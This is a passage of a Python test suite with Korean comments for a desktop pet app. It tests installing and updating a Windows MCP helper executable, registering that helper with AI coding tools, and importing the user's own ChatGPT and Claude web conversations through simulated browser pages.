    def test_helper_not_used_from_source_or_other_os(self):
        dev = integrations.server_command()
        self.assertEqual((len(dev), dev[-1], Path(dev[1]).name), (3, "--mcp", "mochi.pyw"))      # 소스로 돌릴 때는 예전 그대로
        self.assertIsNone(integrations.install_helper())
        self.freeze()                                                                # 배포판인데 작은 exe 가 안 들어 있는 빌드
        self.assertIsNone(integrations.install_helper())
        self.assertEqual(integrations.server_command(), [sys.executable, "--mcp"])
        self.put(b"MZ" + b"v1" * 3000)
        fake = types.SimpleNamespace(platform="darwin", executable=sys.executable)
        integrations.sys = fake                                                      # macOS 배포판: 꺼내 두는 방식은 Windows 전용
        try:
            self.assertIsNone(integrations.install_helper())
            self.assertEqual(integrations.server_command(), [sys.executable, "--mcp"])
        finally:
            integrations.sys = sys
        self.assertFalse(integrations.helper_path().exists())
        # 본체 안에는 없고 Mochi.exe 옆(다운로드 폴더일 수 있음)에만 놓인 같은 이름의 파일은 꺼내 쓰지 않음
        settings.APP_DIR, settings.RES_DIR = self.bundle, Path(SANDBOX) / "unpacked"
        self.assertIsNone(integrations.install_helper())
        self.assertEqual(integrations.server_command(), [sys.executable, "--mcp"])
        self.assertFalse(integrations.helper_path().exists())
        if sys.platform == "win32":
            # Mochi.exe 를 임시 폴더에서 바로 실행한 경우: 본체가 풀리는 폴더가 exe 폴더 '안'에 생김. 그래도 본체 안의 것은 씀
            settings.APP_DIR, settings.RES_DIR = self.bundle.parent, self.bundle
            self.assertEqual(integrations.install_helper(), integrations.helper_path())
            self.assertEqual(integrations.server_command(), [str(integrations.helper_path())])
            self.assertTrue(integrations.remove_helper())
        settings.resource = lambda name: 1 / 0                                       # 무슨 일이 있어도 예외를 내지 않음
        self.assertIsNone(integrations.install_helper())
        self.assertEqual(integrations.server_command(), [sys.executable, "--mcp"])
        self.assertTrue(integrations.remove_helper())                                # 없는 폴더를 지우라고 해도 문제없음

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_helper_install_update_and_cheap_check(self):
        v1, v2, v3 = b"MZ" + b"v1" * 3000, b"MZ" + b"v2" * 3000, b"MZ" + b"v3" * 5000
        dst = self.freeze(v1)
        self.assertEqual(dst, settings.LOCAL_DIR / "mcp" / "MochiMemory.exe")
        self.assertEqual(integrations.install_helper(), dst)
        self.assertEqual(dst.read_bytes(), v1)
        self.assertEqual(integrations.server_command(), [str(dst)])
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])                   # 임시 파일이 남지 않음
        # 평소(이미 같은 파일이 있음): 프로세스마다 내용 확인은 한 번, 그 뒤로는 두 파일의 크기·시각만 봄
        n = {"sig": 0, "sha": 0, "copy": 0}
        real = (integrations._sig, integrations._sha, integrations.shutil.copyfile)

        def count(key, fn):
            def wrapped(*a, **k):
                n[key] += 1
                return fn(*a, **k)
            return wrapped
        integrations._sig, integrations._sha = count("sig", real[0]), count("sha", real[1])
        try:
            self.forget_helper()                                                     # 펫을 새로 켬
            self.assertEqual(integrations.install_helper(), dst)
            self.assertEqual(n, {"sig": 2, "sha": 2, "copy": 0})
            for _ in range(5):
                self.assertEqual(integrations.server_command(), [str(dst)])
            self.assertEqual(n, {"sig": 12, "sha": 2, "copy": 0})                    # 파일을 다시 읽지 않음
        finally:
            integrations._sig, integrations._sha = real[0], real[1]
        mtime = dst.stat().st_mtime_ns
        self.assertEqual(integrations.install_helper(), dst)
        self.assertEqual(dst.stat().st_mtime_ns, mtime)                              # 같으면 건드리지 않음
        # 새 버전: 크기가 같아도 내용이 다르면 바꿈 / 크기가 다르면 바로 바꿈 / 꺼내 둔 게 망가졌거나 없어져도 되살림
        for content in (v2, v3):
            self.put(content)
            self.assertEqual(integrations.install_helper(), dst)
            self.assertEqual(dst.read_bytes(), content)
        dst.write_bytes(b"x" * len(v3))
        # (파일 시각이 15ms 단위로만 바뀌는 PC 에서는 방금 놓은 파일과 시각이 같게 찍힐 수 있음 → 시험에서는 확실히 다르게 해 둠)
        os.utime(dst, (time.time() + 5, time.time() + 5))
        self.assertEqual(integrations.server_command(), [str(dst)])
        self.assertEqual(dst.read_bytes(), v3)
        dst.unlink()
        self.assertEqual(integrations.server_command(), [str(dst)])
        self.assertEqual(dst.read_bytes(), v3)
        # 복사하다 실패하면(디스크 가득 등) 반쪽짜리를 제자리에 두지 않음: 예전 것이 그대로 남고 임시 파일도 없음
        self.put(v1)

        def short_copy(src, tmp):
            Path(tmp).write_bytes(v1[:100])
        integrations.shutil.copyfile = short_copy
        try:
            self.assertEqual(integrations.install_helper(), dst)
        finally:
            integrations.shutil.copyfile = real[2]
        self.assertEqual(dst.read_bytes(), v3)
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])
        self.forget_helper()
        self.assertEqual(integrations.install_helper(), dst)
        self.assertEqual(dst.read_bytes(), v1)
        (dst.parent / "MochiMemory.exe.999-1.tmp").write_bytes(b"old")               # 예전에 쓰다 만 임시 파일 (오래된 것만 치움)
        os.utime(dst.parent / "MochiMemory.exe.999-1.tmp", (time.time() - 3600,) * 2)
        (dst.parent / "MochiMemory.old-1.exe").write_bytes(b"old")                   # 예전에 비켜 둔 것
        self.forget_helper()
        self.assertEqual(integrations.install_helper(), dst)
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])
        self.assertTrue(integrations.remove_helper())
        self.assertFalse(dst.parent.exists())

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_helper_replaced_while_an_ai_app_is_running_it(self):
        exe = Path(os.environ.get("SystemRoot") or r"C:\Windows") / "System32" / "sort.exe"      # 입력을 기다리며 떠 있는 작은 exe
        if not exe.exists():
            self.skipTest("sort.exe 가 없음")
        v1 = exe.read_bytes()
        v2 = v1 + b"\0" * 64                                                         # '새 버전'
        dst = self.freeze(v1)
        self.assertEqual(integrations.install_helper(), dst)
        p = subprocess.Popen([str(dst)], stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                             creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))    # 다른 AI 앱이 기억 도구를 띄워 둔 상태
        try:
            time.sleep(0.3)
            if p.poll() is not None:
                self.skipTest("꺼내 둔 exe 를 띄우지 못함")
            probe = dst.with_name("probe.bin")
            probe.write_bytes(v2)
            with self.assertRaises(PermissionError):
                os.replace(probe, dst)                                               # 실행 중인 exe 는 덮어쓸 수 없음 (윈도우)
            probe.unlink()
            self.put(v2)
            self.assertEqual(integrations.install_helper(), dst)
            self.assertEqual(dst.read_bytes(), v2)                                   # 그래도 새 버전이 제자리에 놓임
            old = list(dst.parent.glob("MochiMemory.old-*.exe"))
            self.assertEqual(len(old), 1)                                            # 돌고 있는 예전 것은 비켜 둠
            self.assertEqual(old[0].read_bytes(), v1)
            self.assertIsNone(p.poll())                                              # 돌던 것은 계속 돎
            self.assertEqual(integrations.server_command(), [str(dst)])
            self.assertEqual(len(self.helper_files()), 2)
            self.forget_helper()
            self.assertEqual(integrations.install_helper(), dst)                     # 다음에 켰을 때: 아직 쓰는 중이면 그대로 둠
            self.assertTrue(old[0].exists())
            self.assertFalse(integrations.remove_helper())                           # 제거: 실행 중인 것은 못 지움 → False
            self.assertTrue(old[0].exists())
        finally:
            p.stdin.close()
            try:
                p.wait(timeout=10)
            except subprocess.TimeoutExpired:
                p.kill()
                p.wait(timeout=10)
        self.assertEqual(integrations.install_helper(), dst)                         # 그 앱이 끝난 뒤: 비켜 둔 것을 치움
        end = time.time() + 5
        while time.time() < end and len(self.helper_files()) > 1:
            time.sleep(0.1)
            self.forget_helper()
            integrations.install_helper()
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])
        self.assertEqual(dst.read_bytes(), v2)
        self.assertTrue(integrations.remove_helper())
        self.assertFalse(dst.parent.exists())

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_helper_that_cannot_be_replaced_keeps_working(self):
        v1, v2 = b"MZ" + b"v1" * 3000, b"MZ" + b"v2" * 4000
        dst = self.freeze(v1)
        self.assertEqual(integrations.install_helper(), dst)
        copies = []
        real = integrations.shutil.copyfile
        integrations.shutil.copyfile = lambda a, b: (copies.append(1), real(a, b))[1]
        try:
            with open(dst, "rb"):                                                    # 백신 등이 잡고 있음: 덮어쓰기도 이름 바꾸기도 안 됨
                self.put(v2)
                for _ in range(4):                                                   # 등록 명령이 왔다 갔다 하지 않고, 매번 복사하지도 않음
                    self.assertEqual(integrations.server_command(), [str(dst)])
                self.assertEqual(len(copies), 1)
                self.assertEqual(dst.read_bytes(), v1)
                self.assertEqual(self.helper_files(), ["MochiMemory.exe"])
            self.assertEqual(integrations.server_command(), [str(dst)])
            self.assertEqual(dst.read_bytes(), v1)                                   # 잠깐 쉬는 동안은 예전 것
            integrations._helper_wait = 0.0                                          # 쉬는 시간이 지남
            self.assertEqual(integrations.server_command(), [str(dst)])
            self.assertEqual(dst.read_bytes(), v2)
        finally:
            integrations.shutil.copyfile = real

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_helper_that_cannot_be_read_right_now_is_still_used(self):
        # 같은 파일이 이미 꺼내져 있는데, 펫을 켠 직후 첫 확인 때 다른 프로그램이 그 파일을 혼자 잡고 있음(읽기 공유 없음)
        # → 예전에는 None 을 돌려줘서 등록 명령이 'Mochi.exe --mcp' 로 바뀌었다가 다음에 다시 돌아왔음 (CLI 를 몇 번씩 더 띄움)
        import ctypes
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.CreateFileW.restype = ctypes.c_void_p
        k32.CreateFileW.argtypes = [ctypes.c_wchar_p, ctypes.c_uint32, ctypes.c_uint32, ctypes.c_void_p, ctypes.c_uint32, ctypes.c_uint32, ctypes.c_void_p]
        k32.CloseHandle.argtypes = [ctypes.c_void_p]
        v1, v2 = b"MZ" + b"v1" * 3000, b"MZ" + b"v2" * 3000
        dst = self.freeze(v1)
        self.assertEqual(integrations.install_helper(), dst)
        self.forget_helper()                                                         # 펫을 새로 켬
        h = k32.CreateFileW(str(dst), 0x80000000, 0, None, 3, 0, None)               # GENERIC_READ, 공유 없음, OPEN_EXISTING
        self.assertNotIn(h, (None, ctypes.c_void_p(-1).value))
        try:
            with self.assertRaises(PermissionError):
                dst.read_bytes()
            for _ in range(3):
                self.assertEqual(integrations.install_helper(), dst)
                self.assertEqual(integrations.server_command(), [str(dst)])
            self.assertGreater(integrations._helper_wait, time.time())               # 매번 다시 읽어 보지 않고 잠깐 쉼
            self.put(v2)                                                             # 그 사이 새 버전이 와도 마찬가지
            self.assertEqual(integrations.server_command(), [str(dst)])
        finally:
            k32.CloseHandle(h)
        self.assertEqual(dst.read_bytes(), v1)
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])
        integrations._helper_wait = 0.0                                              # 쉬는 시간이 지남 → 다시 확인하고 새 버전으로
        self.assertEqual(integrations.server_command(), [str(dst)])
        self.assertEqual(dst.read_bytes(), v2)
        # 등록까지: 잡혀 있는 동안에도 적어 둔 명령과 같으므로 CLI 를 띄우지 않음
        integrations.USER_CLAUDE_DIR.mkdir(parents=True, exist_ok=True)
        self.assertEqual(integrations.register_all()["claude_code"], "added")
        self.assertTrue(self.calls())                                                # (기록을 비움)
        self.forget_helper()
        h = k32.CreateFileW(str(dst), 0x80000000, 0, None, 3, 0, None)
        try:
            self.assertEqual(integrations.register_all()["claude_code"], "already")
        finally:
            k32.CloseHandle(h)
        self.assertEqual(self.calls(), [])

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_helper_install_from_two_threads(self):
        v1 = b"MZ" + os.urandom(300_000)
        dst = self.freeze(v1)
        copies, got = [], []
        real = integrations.shutil.copyfile
        integrations.shutil.copyfile = lambda a, b: (copies.append(1), real(a, b))[1]
        gate = threading.Barrier(8)

        def work():
            gate.wait()
            got.append(integrations.install_helper())
            got.append(Path(integrations.server_command()[0]))
        try:
            ts = [threading.Thread(target=work) for _ in range(8)]
            [t.start() for t in ts]
            [t.join(30) for t in ts]
        finally:
            integrations.shutil.copyfile = real
        self.assertEqual(got, [dst] * 16)
        self.assertEqual(len(copies), 1)                                             # 한 번만 복사
        self.assertEqual(dst.read_bytes(), v1)
        self.assertEqual(self.helper_files(), ["MochiMemory.exe"])

    @unittest.skipUnless(sys.platform == "win32", "꺼내 두는 방식은 Windows 전용")
    def test_old_registrations_move_to_the_helper(self):
        integrations.USER_CLAUDE_DIR.mkdir(parents=True)
        integrations.USER_CODEX_DIR.mkdir(parents=True)
        self.cfg.parent.mkdir(parents=True)
        self.cfg.write_text(json.dumps({"mcpServers": {"github": {"command": "npx"}}}), encoding="utf-8")
        dst = self.freeze()                                                          # 예전 배포판: 본체 --mcp 로 등록
        old = [sys.executable, "--mcp"]
        self.assertEqual(integrations.register_all(), {"claude_desktop": "added", "claude_code": "added", "codex": "added"})
        self.assertEqual((self.reg("claude"), self.reg("codex")), ({integrations.SERVER_NAME: old},) * 2)
        self.assertEqual(json.loads(self.cfg.read_text(encoding="utf-8"))["mcpServers"][integrations.SERVER_NAME],
                         {"command": old[0], "args": ["--mcp"]})
        self.calls()
        self.put(b"MZ" + b"v1" * 3000)                                               # 새 배포판으로 바꿔 켬: 작은 exe 가 들어 있음
        self.forget_helper()
        new = [str(dst)]
        # 시작할 때의 조용한 확인(force 없음)만으로 세 곳 모두 새 경로로 옮겨짐
        self.assertEqual(integrations.register_all(), {"claude_desktop": "added", "claude_code": "added", "codex": "added"})
        self.assertEqual((self.reg("claude"), self.reg("codex")), ({integrations.SERVER_NAME: new},) * 2)
        calls = self.calls()
        self.assertIn(["claude", "mcp", "remove", "-s", "user", integrations.SERVER_NAME], calls)
        self.assertIn(["codex", "mcp", "remove", integrations.SERVER_NAME], calls)
        self.assertIn(["codex", "mcp", "add", integrations.SERVER_NAME, "--"] + new, calls)
        now = json.loads(self.cfg.read_text(encoding="utf-8"))["mcpServers"]
        self.assertEqual(now, {"github": {"command": "npx"}, integrations.SERVER_NAME: {"command": new[0], "args": []}})
        self.assertEqual(json.loads(integrations.STATE.read_text(encoding="utf-8"))["claude_code"], new)
        self.assertTrue(dst.exists())
        # 그다음부터는 아무것도 실행하지 않음
        self.assertEqual(integrations.register_all(), {"claude_desktop": "already", "claude_code": "already", "codex": "already"})
        self.assertEqual(self.calls(), [])
        # '기억 공유'를 끄는 것(해제)은 꺼내 둔 파일을 지우지 않음. 지우는 건 '모찌 제거' 때 remove_helper 로
        self.assertEqual(integrations.unregister_all(), {"claude_desktop": "removed", "claude_code": "removed", "codex": "removed"})
        self.assertTrue(dst.exists())
        self.assertTrue(integrations.remove_helper())
        self.assertFalse(dst.parent.exists())


# ================================================================ websync (가짜 페이지로 흐름 검사)
class FakeClock:
    """websync 안의 time 을 대신함: sleep 이 실제로 기다리지 않고 시계만 돌림"""

    def __init__(self):
        self.now = 1_800_000_000.0

    def time(self):
        return self.now

    def sleep(self, sec):
        self.now += max(sec, 0.001)


class FakeSite:
    def __init__(self, convs=None, title="ChatGPT", logged_out=False, fallback_text="", boom=False):
        self.convs = convs if convs is not None else {}      # {id: [messages] | Exception}
        self.order = list(self.convs)
        self.title, self.logged_out, self.fallback_text, self.boom = title, logged_out, fallback_text, boom
        self.opened, self.kick, self.titles = [], set(), {}


class FakePage:
    def __init__(self, world, site, spec):
        self.world, self.site, self.spec, self.path, self.tid = world, site, spec, "/", "t"

    def call(self, method, params=None, timeout=30):
        if method == "Page.navigate":
            self.path = params["url"].replace(self.spec["url"].rstrip("/"), "")
            self.site.opened.append(self.path)
            if self.path in self.site.kick:                   # 세션이 끊겨 로그인 화면으로 튕김
                self.path, self.site.logged_out = "/auth/login", True
            if self.world.on_open:
                self.world.on_open(self.path)
        return {}

    def eval(self, js, timeout=30):
        s = self.site
        if s.boom:
            raise RuntimeError("브라우저가 응답하지 않아요")
        if js == websync.CHALLENGE_JS:
            return s.title.lower().startswith("just a moment")
        if js == "location.href":
            return self.spec["url"].rstrip("/") + self.path
        if js == self.spec["list"]:
            return json.dumps([{"id": c, "title": s.titles.get(c, "제목 " + c[-1])} for c in s.order])
        if js == self.spec["logged_out"]:
            return s.logged_out
        if js == self.spec["collect"]:
            v = s.convs.get(self.path, [])
            return json.dumps(v(self.world.clock.now) if callable(v) else v)
        if js == websync.FALLBACK_JS:
            return json.dumps([{"role": "unknown", "text": t} for t in s.fallback_text.split("\n\n") if t])
        if js.startswith("location.pathname.replace"):
            return json.loads(js.split("=== ")[1].split(" &&")[0]) == self.path
        return True                                           # readyState 등

    def close(self):
        pass


class FakeBrowser:
    world = None

    def __init__(self, stop=None):
        self.stop = stop
        self.proc = None
        FakeBrowser.world.browsers += 1

    def page(self, url):
        w = FakeBrowser.world
        site = next(k for k, v in w.table.items() if v["url"] == url)
        return FakePage(w, w.sites[site], w.table[site])

    def close_page(self, page):
        pass

    def request_close(self):
        pass

    def close(self):
        FakeBrowser.world.closed += 1


class World:
    def __init__(self, **sites):
        self.sites, self.table, self.clock = sites, websync._sites(), FakeClock()
        self.browsers = self.closed = 0
        self.on_open = None


def U(t):
    return {"role": "user", "text": t}


def A(t):
    return {"role": "assistant", "text": t}


@unittest.skipUnless(sys.platform == "win32", "웹 대화 자동 가져오기는 Windows 에서만 (다른 OS 에서는 sync_once 가 바로 거절함)")
class WebsyncFlowTest(unittest.TestCase):
    def setUp(self):
        websync.reset_state()
        bridge.reset_store()
        websync.PROFILE.mkdir(parents=True, exist_ok=True)
        try:
            websync.SELECTORS_FILE.unlink()
        except OSError:
            pass
        self._orig = (websync.Browser, websync.time, websync._prune_caches)
        websync.Browser = FakeBrowser
        websync._prune_caches = lambda *a, **k: 0
        self.inbox = []
        self.bridge = bridge.Bridge(lambda s, t, m: self.inbox.append((s, t, m)), lambda: "모찌")

    def tearDown(self):
        websync.Browser, websync.time, websync._prune_caches = self._orig
        websync._login = None

    def run_sync(self, world, **kw):
        FakeBrowser.world = world
        websync.time = world.clock
        try:
            return websync.sync_once(self.bridge.ingest, **kw)
        finally:
            websync.time = self._orig[1]

    def marks(self):
        d = json.loads(websync.SEEN_FILE.read_text(encoding="utf-8"))
        return sorted(k for k in d if not k.startswith("_"))

    def test_refusals(self):
        shutil.rmtree(websync.PROFILE)
        w = World()
        self.assertEqual(self.run_sync(w), {"error": "먼저 로그인 창을 열어 로그인해주세요"})
        self.assertFalse(websync.PROFILE.exists())                    # 동기화가 프로필 폴더를 만들지 않음
        websync.PROFILE.mkdir(parents=True)

        class Open:
            def poll(self):
                return None
        websync._login = Open()
        self.assertTrue(websync.login_open())
        self.assertEqual(self.run_sync(w), {"error": "로그인 창이 아직 열려 있어요. 창을 닫은 뒤 다시 눌러주세요"})
        websync._login = None
        self.assertFalse(websync.login_open())
        self.assertTrue(websync._lock.acquire(blocking=False))
        try:
            self.assertTrue(websync.busy())
            self.assertIn("이미 동기화", self.run_sync(w)["error"])
            with self.assertRaises(RuntimeError):
                websync.login_window()                                # 동기화 중에는 로그인 창을 띄우지 않음 (브라우저 실행 전 거절)
        finally:
            websync._lock.release()
        self.assertFalse(websync.busy())
        self.assertEqual(w.browsers, 0)

    def test_marks_only_what_was_read(self):
        convs = {"/c/a": [U("나는 고양이를 키워"), A("귀엽겠어요")], "/c/b": [], "/c/d": [U("주말엔 등산을 가"), A("좋네요")]}
        w = World(chatgpt=FakeSite(convs), claude=FakeSite({}, title="Claude", logged_out=True))
        rep = self.run_sync(w)
        self.assertEqual(rep["chatgpt"], {"status": "ok", "checked": 3, "new": 4, "failed": 1, "remaining": 1})
        self.assertEqual(rep["claude"]["status"], "login")
        self.assertEqual(self.marks(), ["/c/a", "/c/d"])              # 못 읽은 /c/b 는 읽음으로 표시하지 않음
        self.assertTrue(websync.ever_ok("chatgpt"))
        self.assertFalse(websync.ever_ok("claude"))
        self.assertEqual((w.browsers, w.closed), (1, 1))
        self.assertEqual([x[1] for x in self.inbox], ["제목 a", "제목 d"])
        # 다음 실행: 못 읽은 것 + 맨 위 대화만 다시 엶 (맨 위는 중복이라 새 메시지 0)
        w2 = World(chatgpt=FakeSite(convs), claude=FakeSite({}, title="Claude", logged_out=True))
        rep = self.run_sync(w2)
        self.assertEqual(sorted(w2.sites["chatgpt"].opened), ["/c/a", "/c/b"])
        self.assertEqual((rep["chatgpt"]["new"], rep["chatgpt"]["failed"]), (0, 1))

    def test_unreadable_never_marks_and_stops_early(self):
        convs = {f"/c/{x}": [] for x in "abcdef"}
        w = World(chatgpt=FakeSite(convs))
        rep = self.run_sync(w, sites=("chatgpt",))
        self.assertEqual(rep["chatgpt"]["status"], "unreadable")
        self.assertEqual((rep["chatgpt"]["checked"], rep["chatgpt"]["failed"], rep["chatgpt"]["new"]), (2, 2, 0))
        self.assertEqual(self.marks(), [])
        self.assertEqual(rep["chatgpt"]["remaining"], 6)
        self.assertTrue(websync.ever_ok("chatgpt"))                   # 로그인은 돼 있음 (목록은 보였음)

    def test_fallback_reads_main_text_when_selectors_miss(self):
        para = "\n\n".join(f"문단 {i} " + "가" * 60 for i in range(6))
        w = World(claude=FakeSite({"/chat/a": [], "/chat/b": []}, title="Claude", fallback_text=para))
        rep = self.run_sync(w, sites=["claude"])
        self.assertEqual((rep["claude"]["status"], rep["claude"]["fallback"], rep["claude"]["failed"]), ("ok", 2, 0))
        self.assertEqual(rep["claude"]["new"], 6)                     # 두 대화의 글이 같아서 두 번째는 전부 중복
        self.assertEqual(self.marks(), ["/chat/a", "/chat/b"])
        self.assertEqual({m["role"] for m in self.inbox[0][2]}, {"unknown"})
        self.assertIn("대화: 문단 0", bridge.inbox_next()[0])

    def test_login_empty_blocked(self):
        w = World(chatgpt=FakeSite({}), claude=FakeSite({"/chat/a": [U("안녕하세요 반가워요")]}, title="Claude"))
        rep = self.run_sync(w)
        self.assertEqual(rep["chatgpt"]["status"], "empty")           # 로그인한 적 없는 사이트
        self.assertEqual(rep["claude"]["status"], "ok")
        w = World(claude=FakeSite({}, title="Claude"))
        self.assertEqual(self.run_sync(w, sites=("claude",))["claude"]["status"], "login")    # 전에는 보였던 목록이 사라짐
        # 검문은 제목으로만 판단: 본문(대화 제목)에 cloudflare 가 있어도 막힌 게 아님
        w = World(chatgpt=FakeSite({"/c/a": [U("Cloudflare Workers 배포 오류 좀 봐줘"), A("just a moment...")]}))
        self.assertEqual(self.run_sync(w, sites=("chatgpt",))["chatgpt"]["status"], "ok")
        w = World(chatgpt=FakeSite({"/c/z": [U("읽히면 안 되는 대화")]}, title="Just a moment..."))
        rep = self.run_sync(w, sites=("chatgpt",))
        self.assertEqual((rep["chatgpt"]["status"], rep["chatgpt"]["checked"]), ("blocked", 0))
        self.assertEqual(w.sites["chatgpt"].opened, [])               # 막히면 더 건드리지 않고 멈춤

    def test_login_lost_in_the_middle(self):
        site = FakeSite({"/c/a": [U("첫 대화는 읽힘")], "/c/b": [U("여기서 로그인이 풀림")], "/c/d": [U("여긴 안 감")]})
        site.kick = {"/c/b"}
        rep = self.run_sync(World(chatgpt=site), sites=("chatgpt",))
        self.assertEqual((rep["chatgpt"]["status"], rep["chatgpt"]["checked"], rep["chatgpt"]["failed"]), ("login", 2, 1))
        self.assertEqual(self.marks(), ["/c/a"])
        self.assertEqual(site.opened, ["/c/a", "/c/b"])

    def test_one_site_failing_does_not_abort_the_other(self):
        w = World(chatgpt=FakeSite(boom=True), claude=FakeSite({"/chat/a": [U("클로드 쪽은 읽혀야 해")]}, title="Claude"))
        rep = self.run_sync(w)
        self.assertEqual(rep["chatgpt"]["status"], "error")
        self.assertTrue(rep["chatgpt"]["error"])
        self.assertEqual((rep["claude"]["status"], rep["claude"]["new"]), ("ok", 1))
        self.assertEqual(self.marks(), ["/chat/a"])
        self.assertNotIn("error", rep)
        # ingest 가 실패해도(디스크 등) 읽음으로 표시하지 않고, 이미 읽은 것의 표시는 저장됨
        w = World(claude=FakeSite({"/chat/b": [U("새 대화")], "/chat/a": [U("클로드 쪽은 읽혀야 해")]}, title="Claude"))
        FakeBrowser.world = w
        websync.time = w.clock

        def bad(payload):
            raise OSError("disk full")
        rep = websync.sync_once(bad, sites=("claude",))
        self.assertEqual(rep["claude"]["status"], "error")
        self.assertIn("저장하지 못했어요 (OSError)", rep["claude"]["error"])      # '화면 구조 변경'이나 '연결 끊김'이라고 하지 않음
        self.assertEqual(self.marks(), ["/chat/a"])
        self.assertEqual(w.closed, 1)

    def test_one_conversation_failing_to_store_does_not_starve_the_rest(self):
        convs = {f"/c/{x}": [U(f"{x} 대화의 말")] for x in "abcd"}

        def picky(payload):
            if payload["title"] == "제목 b":
                raise ValueError("이 대화만 저장이 안 됨")
            return self.bridge.ingest(payload)
        for run in range(websync.SKIP_AFTER):
            w = World(chatgpt=FakeSite(convs))
            FakeBrowser.world, websync.time = w, w.clock
            rep = websync.sync_once(picky, sites=("chatgpt",))
            websync.time = self._orig[1]
            self.assertEqual((rep["chatgpt"]["status"], rep["chatgpt"]["failed"]), ("ok", 1), run)
            self.assertNotIn("error", rep["chatgpt"])
            self.assertEqual(self.marks(), ["/c/a", "/c/c", "/c/d"])              # 아래 대화들도 읽히고, 실패한 것만 표시 안 됨
            self.assertIn("/c/b", w.sites["chatgpt"].opened)
        w = World(chatgpt=FakeSite(convs))                                        # 계속 안 되면 그 대화는 그만 열어 봄
        FakeBrowser.world, websync.time = w, w.clock
        websync.sync_once(picky, sites=("chatgpt",))
        websync.time = self._orig[1]
        self.assertNotIn("/c/b", w.sites["chatgpt"].opened)

    def test_half_cut_emoji_in_title_or_text(self):
        half = "\ud83d"                                                           # 80자에서 잘린 이모지의 앞 반쪽
        site = FakeSite({"/c/a": [U("a 대화")], "/c/b": [U("b 대화 " + half), A("답 " + half)], "/c/c": [U("c 대화")], "/c/d": [U("d 대화")]})
        site.titles = {"/c/b": "긴 제목 " * 15 + "가나다라" + half}
        self.assertEqual(len(site.titles["/c/b"]), 80)
        for run in range(2):
            w = World(chatgpt=site)
            site.opened = []
            rep = self.run_sync(w, sites=("chatgpt",))
            self.assertEqual(rep["chatgpt"]["status"], "ok", rep)
            self.assertEqual(rep["chatgpt"]["failed"], 0)
        self.assertEqual(self.marks(), ["/c/a", "/c/b", "/c/c", "/c/d"])
        bridge.INBOX.read_bytes().decode("utf-8")                                 # 수신함이 올바른 UTF-8
        self.assertEqual([t for _, t, _ in self.inbox][1], ("긴 제목 " * 15 + "가나다라").strip())
        self.assertEqual(websync._parse(json.dumps([{"id": "/c/x", "title": "t" + half}]), "list"), [{"id": "/c/x", "title": "t"}])
        self.assertEqual(websync._parse(json.dumps([{"role": "user", "text": half}, {"role": "user", "text": "말" + half}]), "msgs"),
                         [{"role": "user", "text": "말"}])

    def test_error_messages_say_what_happened(self):
        self.assertEqual(websync._msg(RuntimeError("브라우저가 응답하지 않아요")), "브라우저가 응답하지 않아요")
        self.assertIn("연결이 끊겼어요 (ConnectionResetError)", websync._msg(ConnectionResetError()))
        self.assertNotIn("연결", websync._msg(UnicodeEncodeError("utf-8", "x", 0, 1, "surrogates not allowed")))
        self.assertIn("(KeyError)", websync._msg(KeyError("x")))

    def test_rereads_conversations_that_moved_up(self):
        convs = {f"/c/{x}": [U(f"{x} 대화의 첫 메시지")] for x in "abcd"}
        w = World(chatgpt=FakeSite(convs))
        self.assertEqual(self.run_sync(w, sites=("chatgpt",))["chatgpt"]["new"], 4)
        # /c/c 에 새 메시지가 생겨 맨 위로, /c/d 는 그대로 아래
        convs2 = {"/c/c": convs["/c/c"] + [A("답변이야"), U("c 대화에 덧붙인 말")], "/c/a": convs["/c/a"], "/c/b": convs["/c/b"], "/c/d": convs["/c/d"]}
        w = World(chatgpt=FakeSite(convs2))
        rep = self.run_sync(w, sites=("chatgpt",))
        self.assertEqual(w.sites["chatgpt"].opened, ["/c/c"])
        self.assertEqual((rep["chatgpt"]["checked"], rep["chatgpt"]["new"], rep["chatgpt"]["remaining"]), (1, 2, 0))
        # /c/d 가 /c/a, /c/b 위로 올라옴(맨 위는 아님) + 한도 때문에 이번에 못 읽으면 다음 실행에서 읽음
        convs3 = {"/c/c": convs2["/c/c"], "/c/d": convs["/c/d"] + [U("d 대화에 덧붙인 말")], "/c/a": convs["/c/a"], "/c/b": convs["/c/b"]}
        w = World(chatgpt=FakeSite(convs3))
        rep = self.run_sync(w, sites=("chatgpt",), limit=1)
        self.assertEqual((w.sites["chatgpt"].opened, rep["chatgpt"]["remaining"]), (["/c/c"], 1))
        w = World(chatgpt=FakeSite(convs3))
        rep = self.run_sync(w, sites=("chatgpt",), limit=5)
        self.assertEqual(sorted(w.sites["chatgpt"].opened), ["/c/c", "/c/d"])
        self.assertEqual((rep["chatgpt"]["new"], rep["chatgpt"]["remaining"]), (1, 0))

    def test_waits_for_streaming_reply_to_finish(self):
        def growing(now, t0=[None]):
            t0[0] = t0[0] or now
            n = min(5, int((now - t0[0]) / 1.0) + 1)                  # 답변이 5초 동안 자람
            return [U("질문이야"), A("답변 " + "가" * (10 * n))]
        w = World(chatgpt=FakeSite({"/c/a": growing}))
        self.run_sync(w, sites=("chatgpt",))
        self.assertEqual(len(self.inbox[0][2][1]["text"]), len("답변 ") + 50)       # 다 자란 뒤에 읽음

    def test_cancel_stops_promptly_and_keeps_marks(self):
        convs = {f"/c/{x}": [U(f"{x} 대화")] for x in "abcdef"}
        w = World(chatgpt=FakeSite(convs), claude=FakeSite({"/chat/z": [U("여긴 안 가야 함")]}, title="Claude"))
        cancel = threading.Event()
        w.on_open = lambda path: cancel.set() if path == "/c/c" else None       # 세 번째 대화를 여는 순간 사용자가 돌아옴
        rep = self.run_sync(w, cancel=cancel)
        self.assertEqual(rep["chatgpt"]["cancelled"], True)
        self.assertEqual(self.marks(), ["/c/a", "/c/b"])              # 읽은 데까지는 저장
